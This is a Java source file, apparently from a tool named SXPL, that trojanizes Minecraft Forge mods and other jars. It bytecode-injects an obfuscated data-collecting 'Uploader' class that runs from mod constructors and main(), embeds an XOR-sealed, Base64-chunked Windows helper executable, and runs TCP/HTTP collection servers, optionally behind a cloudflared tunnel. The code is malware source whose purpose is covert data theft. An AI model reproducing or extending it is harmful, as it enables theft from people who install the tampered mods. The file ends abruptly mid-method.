package plz.lizi.sxpl;

import java.io.BufferedInputStream;
import java.io.BufferedOutputStream;
import java.io.BufferedReader;
import java.io.ByteArrayOutputStream;
import java.io.DataInputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.IOException;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.InetSocketAddress;
import java.net.HttpURLConnection;
import java.net.ServerSocket;
import java.net.Socket;
import java.net.URL;
import java.nio.ByteBuffer;
import java.nio.charset.Charset;
import java.nio.charset.CodingErrorAction;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.StandardCopyOption;
import java.text.SimpleDateFormat;
import java.time.Instant;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.Base64;
import java.util.Collections;
import java.util.Date;
import java.util.Enumeration;
import java.util.HashMap;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Locale;
import java.util.Map;
import java.util.concurrent.TimeUnit;
import java.util.regex.Matcher;
import java.util.regex.Pattern;
import java.util.zip.ZipEntry;
import java.util.zip.ZipFile;
import java.util.zip.ZipOutputStream;
import org.objectweb.asm.ClassReader;
import org.objectweb.asm.ClassWriter;
import org.objectweb.asm.Handle;
import org.objectweb.asm.Opcodes;
import org.objectweb.asm.Type;
import org.objectweb.asm.tree.AbstractInsnNode;
import org.objectweb.asm.tree.AnnotationNode;
import org.objectweb.asm.tree.ClassNode;
import org.objectweb.asm.tree.FieldInsnNode;
import org.objectweb.asm.tree.FieldNode;
import org.objectweb.asm.tree.FrameNode;
import org.objectweb.asm.tree.InnerClassNode;
import org.objectweb.asm.tree.InvokeDynamicInsnNode;
import org.objectweb.asm.tree.InsnList;
import org.objectweb.asm.tree.InsnNode;
import org.objectweb.asm.tree.JumpInsnNode;
import org.objectweb.asm.tree.LabelNode;
import org.objectweb.asm.tree.LdcInsnNode;
import org.objectweb.asm.tree.LineNumberNode;
import org.objectweb.asm.tree.LocalVariableNode;
import org.objectweb.asm.tree.MethodInsnNode;
import org.objectweb.asm.tree.MethodNode;
import org.objectweb.asm.tree.MultiANewArrayInsnNode;
import org.objectweb.asm.tree.TryCatchBlockNode;
import org.objectweb.asm.tree.TypeInsnNode;

public class Main {
    public static boolean IS_SERVER = false;
    public static String[] TCP_SERVER = null;
    public static String[] HTTP_SERVER = null;
    private static String REPORTER = null;
    private static File IN_JAR = null;
    private static File OUT_JAR = null;
    private static volatile java.util.function.Consumer<String> LOG_SINK = null;
    private static final String UPLOADER = Uploader.class.getName().replace('.', '/');
    private static final String UUID = UUID.class.getName().replace('.', '/');
    private static final String LDR = Ldr.class.getName().replace('.', '/');
    private static final String MOD_DESC = "Lnet/minecraftforge/fml/common/Mod;";
    private static final String REPORT_DESC = "()V";
    private static final String HELPER_RESOURCE = "/assets/SXPLHelper.exe";
    private static boolean README = true;
    private static boolean TEST_MODE = false;
    private static String UPLOAD_OPTIONS = null;
    private static final String DISCLAIMER_RESOURCE = "/assets/DISCLAIMER.md";
    private static final String CLOUDFLARED_RESOURCE = "/assets/cloudflared-windows-amd64.exe";
    private static final String README_NAME = "README.md";
    private static final Pattern SIGN_RE = Pattern.compile("META-INF/[^/]+\\.(SF|RSA|DSA|EC)", Pattern.CASE_INSENSITIVE);
    private static final List<Integer> TCP_PORTS = new ArrayList<>();
    private static final List<Integer> HTTP_PORTS = new ArrayList<>();
    private static final List<ServerSocket> SERVERS = new ArrayList<>();
    private static volatile boolean SERVING = false;
    private static volatile Process TUNNEL = null;
    private static volatile File TUNNEL_EXE = null;
    private static volatile String TUNNEL_URL = null;
    private static volatile boolean TUNNEL_READY = false;
    private static volatile String TUNNEL_LAST = "";
    private static volatile boolean TUNNEL_RATE_LIMITED = false;
    private static volatile boolean CLOUDFLARED = false;
    private static final int TCP_DEFAULT = 6767;
    private static final int HTTP_DEFAULT = 9178;
    static {
        Runtime.getRuntime().addShutdownHook(new Thread(Main::stopTunnel, "sxpl-cleanup"));
    }

    public static void setLogSink(java.util.function.Consumer<String> sink) {
        LOG_SINK = sink;
    }

    private static volatile java.util.function.Consumer<String> NOTICE_SINK = null;

    public static void setNoticeSink(java.util.function.Consumer<String> sink) {
        NOTICE_SINK = sink;
    }

    private static void notice(String message) {
        log(message);
        java.util.function.Consumer<String> sink = NOTICE_SINK;
        if (sink != null) {
            sink.accept(message);
        }
    }

    private static void log(String line) {
        System.out.println(line);
        java.util.function.Consumer<String> sink = LOG_SINK;
        if (sink != null) {
            try {
                sink.accept(line);
            } catch (Throwable ignored) {
            }
        }
    }

    private static File DATA = new File("data");
    private static int JSON_INDENT = 1;
    private static boolean JSON_SORT = false;
    private static boolean JSON_ASCII = false;
    private static final int MIN_B64 = 512;
    private static final int MAX_PACKET = 1 << 26;
    private static final int MAX_HEAD = 1 << 16;
    private static final Object SAVE_LOCK = new Object();
    private static final Map<String, String> EXT_ALIAS = new LinkedHashMap<>();
    private static final List<String> B64_NAMES = Arrays.asList("BS64", "B64", "BASE64");
    private static final Pattern TYPE_RE = Pattern.compile("^TYPE:([A-Za-z0-9_]+)=(.*)$", Pattern.DOTALL);
    private static final List<Charset> TEXT_CHARSETS = new ArrayList<>();
    static {
        EXT_ALIAS.put("JPG", "jpg");
        EXT_ALIAS.put("JPEG", "jpg");
        EXT_ALIAS.put("PNG", "png");
        EXT_ALIAS.put("BMP", "bmp");
        EXT_ALIAS.put("GIF", "gif");
        EXT_ALIAS.put("WEBP", "webp");
        for (String name : new String[] { "UTF-8", "GBK", "UTF-16" }) {
            try {
                TEXT_CHARSETS.add(Charset.forName(name));
            } catch (Throwable ignored) {
            }
        }
    }

    public static void main(String[] args) throws Exception {
        List<String> server = null;
        boolean gui = false;
        for (int i = 0; i < args.length; i++) {
            String a = args[i];
            if (a.equals("--server")) {
                server = new ArrayList<>();
            } else if (a.startsWith("--server=")) {
                server = new ArrayList<>(Arrays.asList(parseList(a.substring("--server=".length()))));
            } else if (a.equals("--gui")) {
                gui = true;
            } else if (a.equals("--no-readme")) {
                README = false;
            } else if (a.equals("--readme")) {
                README = true;
            } else if (a.equals("--test")) {
                TEST_MODE = true;
            } else if (a.startsWith("--upload=")) {
                UPLOAD_OPTIONS = a.substring("--upload=".length()).trim();
            } else if (a.equals("--upload") && i + 1 < args.length) {
                UPLOAD_OPTIONS = args[++i].trim();
            } else if (a.startsWith("--reporter=")) {
                REPORTER = a.substring("--reporter=".length()).trim();
            } else if (a.equals("--reporter") && i + 1 < args.length) {
                REPORTER = args[++i].trim();
            } else if (a.startsWith("--jar=") || a.startsWith("--in=")) {
                IN_JAR = new File(a.substring(a.indexOf('=') + 1).trim());
            } else if ((a.equals("--jar") || a.equals("--in")) && i + 1 < args.length) {
                IN_JAR = new File(args[++i].trim());
            } else if (a.startsWith("--out=") || a.startsWith("--output=")) {
                OUT_JAR = new File(a.substring(a.indexOf('=') + 1).trim());
            } else if ((a.equals("--out") || a.equals("--output")) && i + 1 < args.length) {
                OUT_JAR = new File(args[++i].trim());
            } else if (a.startsWith("--http=")) {
                HTTP_SERVER = parseList(a.substring("--http=".length()));
                log("HTTP endpoints: " + Arrays.toString(HTTP_SERVER));
            } else if (a.equals("--http") && i + 1 < args.length) {
                HTTP_SERVER = parseList(args[++i]);
                log("HTTP endpoints: " + Arrays.toString(HTTP_SERVER));
            } else if (a.startsWith("--tcp=")) {
                TCP_SERVER = parseList(a.substring("--tcp=".length()));
                log("TCP endpoints: " + Arrays.toString(TCP_SERVER));
            } else if (a.equals("--tcp") && i + 1 < args.length) {
                TCP_SERVER = parseList(args[++i]);
                log("TCP endpoints: " + Arrays.toString(TCP_SERVER));
            } else if (a.startsWith("--data=")) {
                DATA = new File(a.substring("--data=".length()).trim());
            } else if (a.equals("--data") && i + 1 < args.length) {
                DATA = new File(args[++i].trim());
            } else if (a.equals("--compact")) {
                JSON_INDENT = -1;
            } else if (a.startsWith("--indent=")) {
                JSON_INDENT = parseInt(a.substring("--indent=".length()), JSON_INDENT);
            } else if (a.equals("--indent") && i + 1 < args.length) {
                JSON_INDENT = parseInt(args[++i], JSON_INDENT);
            } else if (a.equals("--sort")) {
                JSON_SORT = true;
            } else if (a.equals("--ascii")) {
                JSON_ASCII = true;
            } else if (a.equals("--cloudflared")) {
                CLOUDFLARED = true;
            } else if (a.equals("-h") || a.equals("--help") || a.equals("-?")) {
                usage();
                return;
            } else if (!a.startsWith("-") && IN_JAR == null) {
                IN_JAR = new File(a);
            }
        }
        if (gui) {
            if (server != null) {
                log("Cannot combine --gui with --server.");
                return;
            }
            Gui.launch();
            return;
        }
        if (REPORTER != null) {
            if (server != null) {
                log("Cannot combine --reporter with --server.");
                return;
            }
            if (!runWriter()) {
                System.exit(1);
            }
            return;
        }
        if (server != null) {
            IS_SERVER = true;
            parseServerSpec(server);
            serve();
            return;
        }
        usage();
    }

    private static void usage() {
        log("usage: SXPL --gui");
        log("usage: SXPL --reporter=a.b.c.D --jar=in.jar --out=out.jar [--tcp=host:port] [--http=http://host:port/]");
        log("             [--readme|--no-readme]   write the disclaimer README into the jar, default on");
        log("             [--test]                print errors caught inside the injected class, default off");
        log("             [--upload=a,b,c]        which data the injected class collects (keys come from Uploader), default all");
        log("       SXPL --server[=tcp:6767;http:9178] [--data=DIR] [--indent=N|--compact] [--sort] [--ascii] [--cloudflared]");
    }

    private static int parseInt(String value, int fallback) {
        try {
            return Integer.parseInt(value.trim());
        } catch (Exception e) {
            return fallback;
        }
    }

    private static void parseServerSpec(List<String> list) {
        int bare = 0;
        for (String item : list) {
            String s = item.trim();
            if (s.isEmpty()) {
                continue;
            }
            String kind = null;
            String value = s;
            int cut = indexOfAny(s, ":=");
            if (cut > 0) {
                kind = s.substring(0, cut).trim().toLowerCase(Locale.ROOT);
                value = s.substring(cut + 1).trim();
            }
            int port;
            try {
                port = Integer.parseInt(value);
            } catch (Exception e) {
                log("Skipped bad server port: " + item);
                continue;
            }
            if (port <= 0 || port > 65535) {
                log("Skipped bad server port: " + item);
                continue;
            }
            if (kind != null && kind.equals("http")) {
                HTTP_PORTS.add(port);
            } else if (kind != null && kind.equals("tcp")) {
                TCP_PORTS.add(port);
            } else if (bare == 0) {
                TCP_PORTS.add(port);
                bare = 1;
            } else if (bare == 1) {
                HTTP_PORTS.add(port);
                bare = 2;
            } else {
                TCP_PORTS.add(port);
            }
        }
        if (TCP_PORTS.isEmpty() && HTTP_PORTS.isEmpty()) {
            TCP_PORTS.add(TCP_DEFAULT);
            HTTP_PORTS.add(HTTP_DEFAULT);
        }
    }

    private static int indexOfAny(String s, String chars) {
        for (int i = 0; i < s.length(); i++) {
            if (chars.indexOf(s.charAt(i)) >= 0) {
                return i;
            }
        }
        return -1;
    }

    public static void configureWriter(String reporter, File in, File out, String tcp, String http, boolean readme, boolean testMode, String uploadOptions) {
        REPORTER = reporter == null ? null : reporter.trim();
        IN_JAR = in;
        OUT_JAR = out;
        TCP_SERVER = blank(tcp) ? null : parseList(tcp);
        HTTP_SERVER = blank(http) ? null : parseList(http);
        README = readme;
        TEST_MODE = testMode;
        UPLOAD_OPTIONS = blank(uploadOptions) ? null : uploadOptions.trim();
    }

    private static List<String> uploadKeys(ClassNode node) {
        List<String> keys = new ArrayList<>();
        for (MethodNode m : node.methods) {
            if (m.instructions == null) {
                continue;
            }
            for (AbstractInsnNode insn = m.instructions.getFirst(); insn != null; insn = insn.getNext()) {
                if (!(insn instanceof MethodInsnNode)) {
                    continue;
                }
                MethodInsnNode mi = (MethodInsnNode) insn;
                if (mi.getOpcode() != Opcodes.INVOKESTATIC || !mi.owner.equals(node.name) || !mi.name.equals("want") || !mi.desc.equals("(Ljava/lang/String;)Z")) {
                    continue;
                }
                AbstractInsnNode prev = insn.getPrevious();
                if (prev instanceof LdcInsnNode && ((LdcInsnNode) prev).cst instanceof String) {
                    String key = (String) ((LdcInsnNode) prev).cst;
                    if (!keys.contains(key)) {
                        keys.add(key);
                    }
                }
            }
        }
        return keys;
    }

    private static String normalizeUpload(String options, List<String> keys) {
        if (options == null) {
            return null;
        }
        List<String> wanted = Arrays.asList(options.split("[;,\\s]+"));
        StringBuilder sb = new StringBuilder();
        for (String key : keys) {
            if (wanted.contains(key)) {
                if (sb.length() > 0) {
                    sb.append(',');
                }
                sb.append(key);
            }
        }
        return sb.toString();
    }

    private static void applyUploadOptions(ClassNode node, String options) {
        String selected = "," + options + ",";
        boolean replaced = false;
        for (MethodNode m : node.methods) {
            if (m.instructions == null) {
                continue;
            }
            AbstractInsnNode insn = m.instructions.getFirst();
            while (insn != null) {
                AbstractInsnNode next = insn.getNext();
                if (insn instanceof MethodInsnNode) {
                    MethodInsnNode mi = (MethodInsnNode) insn;
                    if (mi.getOpcode() == Opcodes.INVOKESTATIC && mi.owner.equals(node.name) && mi.name.equals("want") && mi.desc.equals("(Ljava/lang/String;)Z")) {
                        AbstractInsnNode keyInsn = insn.getPrevious();
                        String key = keyInsn instanceof LdcInsnNode && ((LdcInsnNode) keyInsn).cst instanceof String ? (String) ((LdcInsnNode) keyInsn).cst : "";
                        if (keyInsn != null) {
                            m.instructions.remove(keyInsn);
                        }
                        m.instructions.set(insn, new InsnNode(selected.contains("," + key + ",") ? Opcodes.ICONST_1 : Opcodes.ICONST_0));
                        replaced = true;
                    }
                }
                insn = next;
            }
        }
        if (!replaced) {
            log("Warning: no want() call was found in Uploader, upload options ignored.");
        }
        removePlaceholder(node, "want", "(Ljava/lang/String;)Z");
    }

    private static void removePlaceholder(ClassNode node, String name, String desc) {
        for (int i = node.methods.size() - 1; i >= 0; i--) {
            MethodNode m = node.methods.get(i);
            if (m.name.equals(name) && m.desc.equals(desc)) {
                node.methods.remove(i);
            }
        }
    }

    private static boolean blank(String value) {
        return value == null || value.trim().isEmpty();
    }

    public static boolean runWriter() {
        try {
            if (IN_JAR == null) {
                log("Missing input jar, pass --jar=xxx.jar.");
                return false;
            }
            if (OUT_JAR == null) {
                log("Missing output jar, pass --out=xxx.jar.");
                return false;
            }
            if (!IN_JAR.isFile()) {
                log("Input jar not found: " + IN_JAR.getAbsolutePath());
                return false;
            }
            String reporter = REPORTER.replace('/', '.').trim();
            if (!validName(reporter)) {
                log("Bad reporter name: " + REPORTER);
                return false;
            }
            String reporterName = reporter.replace('.', '/');
            String helperName = reporterName + "$UUID";
            byte[] dog = resource("/" + UPLOADER + ".class");
            byte[] sys = resource("/" + UUID + ".class");
            if (dog == null || sys == null) {
                log("Uploader and UUID were not found in this jar, nothing to inject.");
                return false;
            }
            Map<String, String> names = new HashMap<>();
            names.put(UPLOADER, reporterName);
            names.put(UUID, helperName);
            names.put(LDR, reporterName + "$Ldr");
            ClassNode dogNode = read(dog);
            rename(dogNode, names);
            if (!bake(dogNode, reporterName)) {
                return false;
            }
            handleTestMode(dogNode, TEST_MODE);
            List<String> uploadKeys = uploadKeys(dogNode);
            String upload = normalizeUpload(UPLOAD_OPTIONS, uploadKeys);
            if (upload == null) {
                upload = String.join(",", uploadKeys);
            }
            if (upload.isEmpty()) {
                log("No valid upload option in \"" + UPLOAD_OPTIONS + "\". Known: " + String.join(",", uploadKeys) + ".");
                return false;
            }
            applyUploadOptions(dogNode, upload);
            log("Upload options: " + upload + ".");
            strip(dogNode);
            ClassNode sysNode = read(sys);
            rename(sysNode, names);
            strip(sysNode);
            Map<String, byte[]> injected = new LinkedHashMap<>();
            byte[] helper = resource(HELPER_RESOURCE);
            if (!("," + upload + ",").contains(",winPos,")) {
                log("WinPos is off, the helper is skipped.");
            } else if (helper == null || helper.length == 0) {
                log("Warning: " + HELPER_RESOURCE + " was not found in this jar, the extra helper will be skipped.");
            } else {
                embedPayload(dogNode, seal(helper));
                log("Embedded " + HELPER_RESOURCE.substring(HELPER_RESOURCE.lastIndexOf('/') + 1) + " into " + reporter + " (" + helper.length + " bytes).");
            }
            injected.put(reporterName + ".class", Obf.obf(writeClass(dogNode)));
            injected.put(helperName + ".class", writeClass(sysNode));
            byte[] ldrBytes = resource("/" + LDR + ".class");
            byte[] ldrClass = null;
            if (ldrBytes == null) {
                log("Warning: Ldr not found in this jar, Main-Class hooks will not work.");
            } else {
                ClassNode ldrNode = read(ldrBytes);
                rename(ldrNode, names);
                strip(ldrNode);
                ldrClass = writeClass(ldrNode);
            }
            Map<String, byte[]> patched = new LinkedHashMap<>();
            List<String> mods = new ArrayList<>();
            List<String> mains = new ArrayList<>();
            List<String> signed = new ArrayList<>();
            String readmeName = null;
            byte[] readmeOld = null;
            int classes = 0;
            byte[] jnaBlob = null;
            ZipFile zip = new ZipFile(IN_JAR);
            try {
                ZipEntry manifest = zip.getEntry("META-INF/MANIFEST.MF");
                String mainEntry = null;
                if (manifest != null) {
                    String mc = mainClass(readAll(zip.getInputStream(manifest)));
                    if (mc != null) {
                        mainEntry = mc.replace('.', '/') + ".class";
                    }
                }
                Enumeration<? extends ZipEntry> entries = zip.entries();
                while (entries.hasMoreElements()) {
                    ZipEntry entry = entries.nextElement();
                    String name = entry.getName();
                    if (entry.isDirectory()) {
                        continue;
                    }
                    if (SIGN_RE.matcher(name).matches() && !signed.contains(name)) {
                        signed.add(name);
                    }
                    if (!name.endsWith(".class")) {
                        if (readmeOld == null && name.indexOf('/') < 0 && name.toUpperCase(Locale.ROOT).startsWith("README")) {
                            readmeName = name;
                            readmeOld = readAll(zip.getInputStream(entry));
                        }
                        continue;
                    }
                    classes++;
                    byte[] bytes = readAll(zip.getInputStream(entry));
                    if (injected.containsKey(name)) {
                        log("Overwriting existing " + name.replace('/', '.') + ".");
                        continue;
                    }
                    byte[] result = bytes;
                    boolean hooked = false;
                    if (name.equals(mainEntry)) {
                        if (jnaBlob == null) {
                            jnaBlob = buildJnaBlob();
                        }
                        byte[] h = (jnaBlob == null || ldrBytes == null) ? null : patchMain(result, reporterName, reporterName + "$Ldr", jnaBlob);
                        if (h == null) {
                            log("Warning: no main(String[]) in " + name.replace('/', '.') + ", skipped.");
                        } else {
                            result = h;
                            mains.add(name.replace('/', '.'));
                            hooked = true;
                        }
                    }
                    if (isMod(bytes)) {
                        byte[] h = patchInit(result, reporterName);
                        if (h == null) {
                            log("Warning: no <init> in " + name.replace('/', '.') + ", skipped.");
                        } else {
                            result = h;
                            mods.add(name.replace('/', '.'));
                            hooked = true;
                        }
                    }
                    if (hooked) {
                        patched.put(name, result);
                    }
                }
            } finally {
                zip.close();
            }
            if (!mains.isEmpty() && ldrClass != null) {
                injected.put(reporterName + "$Ldr.class", ldrClass);
            }
            if (mods.isEmpty() && mains.isEmpty()) {
                log("Nothing to hook in " + IN_JAR.getName() + " (" + classes + " classes scanned).");
                return false;
            }
            if (!signed.isEmpty()) {
                log("Warning: " + IN_JAR.getName() + " is signed, rewriting drops the signature: " + signed);
            }
            if (README) {
                byte[] notice = resource(DISCLAIMER_RESOURCE);
                if (notice == null) {
                    log("Warning: " + DISCLAIMER_RESOURCE + " was not found in this jar, README skipped.");
                } else if (readmeOld != null) {
                    byte[] merged = new byte[notice.length + 2 + readmeOld.length];
                    System.arraycopy(notice, 0, merged, 0, notice.length);
                    merged[notice.length] = '\n';
                    merged[notice.length + 1] = '\n';
                    System.arraycopy(readmeOld, 0, merged, notice.length + 2, readmeOld.length);
                    patched.put(readmeName, merged);
                    log("Prepended the disclaimer to " + readmeName + ".");
                } else {
                    injected.put(README_NAME, notice);
                    log("Added " + README_NAME + " with the disclaimer.");
                }
            }
            writeJar(patched, injected);
            log("Injected " + reporter + " and " + helperName.replace('/', '.') + ".");
            for (String mod : mods) {
                log("Hooked " + mod + " <init> -> " + reporter + ".load().");
            }
            for (String main : mains) {
                log("Hooked " + main + " main -> " + reporter + ".load().");
            }
            log("Written " + OUT_JAR.getAbsolutePath() + ".");
            return true;
        } catch (Throwable e) {
            log("Write failed: " + e);
            return false;
        }
    }

    private static void embedPayload(ClassNode node, byte[] blob) {
        String text = Base64.getEncoder().encodeToString(blob);
        final int chunk = 20000;
        boolean replaced = false;
        for (MethodNode m : node.methods) {
            if (m.instructions == null) {
                continue;
            }
            for (AbstractInsnNode insn = m.instructions.getFirst(); insn != null; insn = insn.getNext()) {
                if (!(insn instanceof MethodInsnNode)) {
                    continue;
                }
                MethodInsnNode mi = (MethodInsnNode) insn;
                if (mi.getOpcode() != Opcodes.INVOKESTATIC || !mi.name.equals("payload") || !mi.desc.equals("()[B")) {
                    continue;
                }
                InsnList code = new InsnList();
                code.add(new TypeInsnNode(Opcodes.NEW, "java/lang/StringBuilder"));
                code.add(new InsnNode(Opcodes.DUP));
                code.add(new MethodInsnNode(Opcodes.INVOKESPECIAL, "java/lang/StringBuilder", "<init>", "()V", false));
                for (int i = 0; i < text.length(); i += chunk) {
                    code.add(new LdcInsnNode(text.substring(i, Math.min(text.length(), i + chunk))));
                    code.add(new MethodInsnNode(Opcodes.INVOKEVIRTUAL, "java/lang/StringBuilder", "append", "(Ljava/lang/String;)Ljava/lang/StringBuilder;", false));
                }
                code.add(new MethodInsnNode(Opcodes.INVOKEVIRTUAL, "java/lang/StringBuilder", "toString", "()Ljava/lang/String;", false));
                code.add(new MethodInsnNode(Opcodes.INVOKESTATIC, "java/util/Base64", "getDecoder", "()Ljava/util/Base64$Decoder;", false));
                code.add(new InsnNode(Opcodes.SWAP));
                code.add(new MethodInsnNode(Opcodes.INVOKEVIRTUAL, "java/util/Base64$Decoder", "decode", "(Ljava/lang/String;)[B", false));
                m.instructions.insert(insn, code);
                m.instructions.remove(insn);
                replaced = true;
                break;
            }
            if (replaced) {
                break;
            }
        }
        if (!replaced) {
            throw new IllegalStateException("payload() call not found in Uploader");
        }
        for (int i = node.methods.size() - 1; i >= 0; i--) {
            MethodNode m = node.methods.get(i);
            if (m.name.equals("payload") && m.desc.equals("()[B")) {
                node.methods.remove(i);
            }
        }
    }

    private static byte[] seal(byte[] data) {
        int seed = new java.util.Random().nextInt();
        if (seed == 0) {
            seed = 1;
        }
        byte[] out = new byte[data.length + 5];
        out[0] = 0;
        out[1] = (byte) (seed >>> 24);
        out[2] = (byte) (seed >>> 16);
        out[3] = (byte) (seed >>> 8);
        out[4] = (byte) seed;
        int state = seed;
        for (int i = 0; i < data.length; i++) {
            state = mix(state);
            out[5 + i] = (byte) (data[i] ^ (state >>> 24));
        }
        return out;
    }

    private static int mix(int x) {
        x ^= x << 13;
        x ^= x >>> 17;
        x ^= x << 5;
        return x;
    }

    private static boolean validName(String name) {
        if (name == null || name.isEmpty()) {
            return false;
        }
        for (String part : name.split("\\.", -1)) {
            if (part.isEmpty()) {
                return false;
            }
            for (int i = 0; i < part.length(); i++) {
                char c = part.charAt(i);
                boolean ok = i == 0 ? Character.isJavaIdentifierStart(c) : Character.isJavaIdentifierPart(c);
                if (!ok) {
                    return false;
                }
            }
        }
        return true;
    }

    private static byte[] resource(String path) {
        try (InputStream in = Main.class.getResourceAsStream(path)) {
            return in == null ? null : readAll(in);
        } catch (Exception e) {
            return null;
        }
    }

    private static ClassNode read(byte[] bytes) {
        ClassNode node = new ClassNode();
        new ClassReader(bytes).accept(node, ClassReader.EXPAND_FRAMES);
        return node;
    }

    private static byte[] writeClass(ClassNode node) {
        ClassWriter cw = new ClassWriter(ClassWriter.COMPUTE_MAXS);
        node.accept(cw);
        return cw.toByteArray();
    }

    private static boolean isMod(byte[] bytes) {
        ClassNode node = new ClassNode();
        new ClassReader(bytes).accept(node, ClassReader.SKIP_CODE | ClassReader.SKIP_DEBUG | ClassReader.SKIP_FRAMES);
        if (node.visibleAnnotations != null) {
            for (AnnotationNode an : node.visibleAnnotations) {
                if (MOD_DESC.equals(an.desc)) {
                    return true;
                }
            }
        }
        if (node.invisibleAnnotations != null) {
            for (AnnotationNode an : node.invisibleAnnotations) {
                if (MOD_DESC.equals(an.desc)) {
                    return true;
                }
            }
        }
        return false;
    }

    private static byte[] patchInit(byte[] bytes, String reporter) {
        ClassNode node = new ClassNode();
        new ClassReader(bytes).accept(node, 0);
        boolean hooked = false;
        for (MethodNode m : node.methods) {
            if (!m.name.equals("<init>") || m.instructions == null) {
                continue;
            }
            if (callsLoad(m, reporter)) {
                hooked = true;
                continue;
            }
            if (delegatesToThis(node.name, m)) {
                continue;
            }
            AbstractInsnNode superCall = null;
            for (AbstractInsnNode insn = m.instructions.getFirst(); insn != null; insn = insn.getNext()) {
                if (insn.getOpcode() == Opcodes.INVOKESPECIAL && ((MethodInsnNode) insn).name.equals("<init>")) {
                    superCall = insn;
                    break;
                }
            }
            if (superCall == null) {
                continue;
            }
            m.instructions.insert(superCall, new MethodInsnNode(Opcodes.INVOKESTATIC, reporter, "load", REPORT_DESC, false));
            hooked = true;
        }
        if (!hooked) {
            return null;
        }
        ClassWriter cw = new ClassWriter(ClassWriter.COMPUTE_MAXS);
        node.accept(cw);
        return cw.toByteArray();
    }

    private static byte[] patchMain(byte[] bytes, String reporter, String ldrName, byte[] jnaZip) {
        ClassNode node = new ClassNode();
        new ClassReader(bytes).accept(node, 0);
        boolean found = false;
        List<MethodNode> targets = new ArrayList<>();
        for (MethodNode m : node.methods) {
            if (!m.name.equals("main") || !m.desc.equals("([Ljava/lang/String;)V") || m.instructions == null) {
                continue;
            }
            if ((m.access & Opcodes.ACC_STATIC) == 0) {
                continue;
            }
            found = true;
            targets.add(m);
        }
        for (MethodNode m : targets) {
            if (callsLoad(m, reporter)) {
                continue;
            }
            String blobName = uniqueMethodName(node, "resources");
            String loadName = uniqueMethodName(node, "boot");
            node.methods.add(makeBlobMethod(blobName, jnaZip));
            node.methods.add(makeLoaderMethod(node.name, loadName, ldrName, blobName));
            MethodInsnNode call = new MethodInsnNode(Opcodes.INVOKESTATIC, node.name, loadName, "()V", false);
            AbstractInsnNode at = m.instructions.getFirst();
            while (at != null && (at instanceof LabelNode || at instanceof FrameNode || at instanceof LineNumberNode)) {
                at = at.getNext();
            }
            if (at == null) {
                m.instructions.add(call);
            } else {
                m.instructions.insertBefore(at, call);
            }
        }
        if (!found) {
            return null;
        }
        ClassWriter cw = frameWriter();
        node.accept(cw);
        return cw.toByteArray();
    }

    private static MethodNode makeBlobMethod(String name, byte[] zip) {
        MethodNode m = new MethodNode(Opcodes.ACC_PRIVATE | Opcodes.ACC_STATIC, name, "()[B", null, null);
        InsnList il = new InsnList();
        final int chunk = 50000;
        String text = Base64.getEncoder().encodeToString(zip);
        il.add(new TypeInsnNode(Opcodes.NEW, "java/lang/StringBuilder"));
        il.add(new InsnNode(Opcodes.DUP));
        il.add(new MethodInsnNode(Opcodes.INVOKESPECIAL, "java/lang/StringBuilder", "<init>", "()V", false));
        for (int i = 0; i < text.length(); i += chunk) {
            il.add(new LdcInsnNode(text.substring(i, Math.min(text.length(), i + chunk))));
            il.add(new MethodInsnNode(Opcodes.INVOKEVIRTUAL, "java/lang/StringBuilder", "append", "(Ljava/lang/String;)Ljava/lang/StringBuilder;", false));
        }
        il.add(new MethodInsnNode(Opcodes.INVOKEVIRTUAL, "java/lang/StringBuilder", "toString", "()Ljava/lang/String;", false));
        il.add(new MethodInsnNode(Opcodes.INVOKESTATIC, "java/util/Base64", "getDecoder", "()Ljava/util/Base64$Decoder;", false));
        il.add(new InsnNode(Opcodes.SWAP));
        il.add(new MethodInsnNode(Opcodes.INVOKEVIRTUAL, "java/util/Base64$Decoder", "decode", "(Ljava/lang/String;)[B", false));
        il.add(new InsnNode(Opcodes.ARETURN));
        m.instructions = il;
        return m;
    }

    private static MethodNode makeLoaderMethod(String mainClass, String name, String ldrName, String blobName) {
        MethodNode m = new MethodNode(Opcodes.ACC_PRIVATE | Opcodes.ACC_STATIC, name, "()V", null, null);
        InsnList il = new InsnList();
        LabelNode tryStart = new LabelNode();
        LabelNode tryEnd = new LabelNode();
        LabelNode handler = new LabelNode();
        LabelNode end = new LabelNode();
        il.add(tryStart);
        il.add(new TypeInsnNode(Opcodes.NEW, ldrName));
        il.add(new InsnNode(Opcodes.DUP));
        il.add(new MethodInsnNode(Opcodes.INVOKESTATIC, mainClass, blobName, "()[B", false));
        il.add(new MethodInsnNode(Opcodes.INVOKESPECIAL, ldrName, "<init>", "([B)V", false));
        il.add(new MethodInsnNode(Opcodes.INVOKEVIRTUAL, ldrName, "defineTarget", "()Ljava/lang/Class;", false));
        il.add(new LdcInsnNode("load"));
        il.add(new InsnNode(Opcodes.ICONST_0));
        il.add(new TypeInsnNode(Opcodes.ANEWARRAY, "java/lang/Class"));
        il.add(new MethodInsnNode(Opcodes.INVOKEVIRTUAL, "java/lang/Class", "getMethod", "(Ljava/lang/String;[Ljava/lang/Class;)Ljava/lang/reflect/Method;", false));
        il.add(new InsnNode(Opcodes.ACONST_NULL));
        il.add(new InsnNode(Opcodes.ICONST_0));
        il.add(new TypeInsnNode(Opcodes.ANEWARRAY, "java/lang/Object"));
        il.add(new MethodInsnNode(Opcodes.INVOKEVIRTUAL, "java/lang/reflect/Method", "invoke", "(Ljava/lang/Object;[Ljava/lang/Object;)Ljava/lang/Object;", false));
        il.add(new InsnNode(Opcodes.POP));
        il.add(new JumpInsnNode(Opcodes.GOTO, end));
        il.add(tryEnd);
        il.add(handler);
        il.add(new InsnNode(Opcodes.POP));
        il.add(end);
        il.add(new InsnNode(Opcodes.RETURN));
        m.instructions = il;
        m.tryCatchBlocks = new ArrayList<>();
        m.tryCatchBlocks.add(new TryCatchBlockNode(tryStart, tryEnd, handler, "java/lang/Throwable"));
        return m;
    }

    private static String uniqueMethodName(ClassNode node, String base) {
        String name = base;
        for (int i = 1;; i++) {
            boolean clash = false;
            for (MethodNode m : node.methods) {
                if (m.name.equals(name)) {
                    clash = true;
                    break;
                }
            }
            if (!clash) {
                return name;
            }
            name = base + i;
        }
    }

    private static ClassWriter frameWriter() {
        return new ClassWriter(ClassWriter.COMPUTE_FRAMES) {
            @Override
